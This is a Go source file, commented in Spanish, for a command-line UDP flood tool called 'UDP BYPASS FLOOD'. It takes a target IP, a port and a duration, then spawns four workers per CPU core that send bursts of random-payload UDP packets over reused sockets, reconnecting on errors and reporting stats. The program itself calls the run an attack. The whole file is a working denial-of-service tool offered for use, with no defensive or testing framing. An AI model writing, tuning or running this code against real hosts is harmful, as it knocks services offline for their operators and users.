package main

import (
	"context"
	"fmt"
	"net"
	"os"
	"runtime"
	"strconv"
	"time"
)

// XorShift64 - generador rápido de números aleatorios
type XorShift64 struct {
	state uint64
}

func NewXorShift64() *XorShift64 {
	return &XorShift64{state: uint64(time.Now().UnixNano()) ^ 0x9E3779B97F4A7C15}
}

func (x *XorShift64) Uint64() uint64 {
	x.state ^= x.state << 13
	x.state ^= x.state >> 7
	x.state ^= x.state << 17
	return x.state
}

func (x *XorShift64) Fill(b []byte) {
	for i := 0; i < len(b); i++ {
		b[i] = byte(x.Uint64())
	}
}

// Udpbypassflood - versión mejorada sin root
// Uso: ./udpbypass <IP> <puerto> <segundos>
func Udpbypassflood(ctx context.Context, target, port string, duration int) {
	raddr, err := net.ResolveUDPAddr("udp", target+":"+port)
	if err != nil {
		fmt.Printf("[ERROR] No se pudo resolver %s:%s -> %v\n", target, port, err)
		return
	}

	// Workers según CPUs disponibles (4x por core)
	n := runtime.NumCPU() * 4
	fmt.Printf("[INFO] CPUs: %d | Workers lanzados: %d\n", runtime.NumCPU(), n)

	for i := 0; i < n; i++ {
		go func(workerID int) {
			rng := NewXorShift64()

			// 64 buffers con tamaños variados (64 - 1400 bytes)
			var bufs [64][]byte
			for j := range bufs {
				size := 64 + int(rng.Uint64()%1337)
				bufs[j] = make([]byte, size)
				rng.Fill(bufs[j])
			}

			idx := uint64(0)

			// Socket persistente - 1 solo DialUDP por worker
			conn, err := net.DialUDP("udp", nil, raddr)
			if err != nil {
				fmt.Printf("[ERROR] Worker %d: DialUDP falló -> %v\n", workerID, err)
				return
			}
			defer conn.Close()

			// Write buffer grande para máximo throughput
			conn.SetWriteBuffer(8 * 1024 * 1024)

			// Contador local para stats
			var packetsSent uint64

			for {
				select {
				case <-ctx.Done():
					fmt.Printf("[INFO] Worker %d detenido | Paquetes enviados: %d\n", workerID, packetsSent)
					return
				default:
					// Ráfaga grande: 64 - 192 paquetes por ciclo
					burst := 64 + int(rng.Uint64()%128)
					for j := 0; j < burst; j++ {
						_, err := conn.Write(bufs[idx%64])
						if err != nil {
							// Error de red - romper ráfaga y re-dialear
							conn.Close()
							newConn, dialErr := net.DialUDP("udp", nil, raddr)
							if dialErr != nil {
								time.Sleep(1 * time.Millisecond)
								break
							}
							conn = newConn
							conn.SetWriteBuffer(8 * 1024 * 1024)
							break
						}
						idx++
						packetsSent++
					}

					// Ceder CPU cada 4096 paquetes para no morir por scheduler
					if idx%4096 == 0 {
						runtime.Gosched()
					}
				}
			}
		}(i)
	}

	<-ctx.Done()
}

// Contador global de paquetes para stats
var globalPackets uint64

func main() {
	if len(os.Args) < 4 {
		fmt.Println("Uso: ./udpbypass <IP> <puerto> <segundos>")
		fmt.Println("Ejemplo: ./udpbypass 1.1.1.1 80 60")
		os.Exit(1)
	}

	target := os.Args[1]
	port := os.Args[2]
	duration, err := strconv.Atoi(os.Args[3])
	if err != nil || duration <= 0 {
		fmt.Println("[ERROR] El tiempo debe ser un número entero positivo")
		os.Exit(1)
	}

	fmt.Printf("╔══════════════════════════════════════════╗\n")
	fmt.Printf("║   UDP BYPASS FLOOD - Sin root            ║\n")
	fmt.Printf("║   Target: %s:%s\n", target, port)
	fmt.Printf("║   Duración: %d segundos\n", duration)
	fmt.Printf("╚══════════════════════════════════════════╝\n\n")

	ctx, cancel := context.WithTimeout(context.Background(), time.Duration(duration)*time.Second)
	defer cancel()

	start := time.Now()

	// Lanzar el flood
	go Udpbypassflood(ctx, target, port, duration)

	// Monitor de stats cada 5 segundos
	ticker := time.NewTicker(5 * time.Second)
	defer ticker.Stop()

	for {
		select {
		case <-ctx.Done():
			elapsed := time.Since(start).Seconds()
			fmt.Printf("\n[INFO] Ataque finalizado. Tiempo total: %.2fs\n", elapsed)
			return
		case <-ticker.C:
			elapsed := time.Since(start).Seconds()
			fmt.Printf("[STATS] Tiempo: %.0fs | Workers activos: %d\n", elapsed, runtime.NumCPU()*4)
		}
	}
}
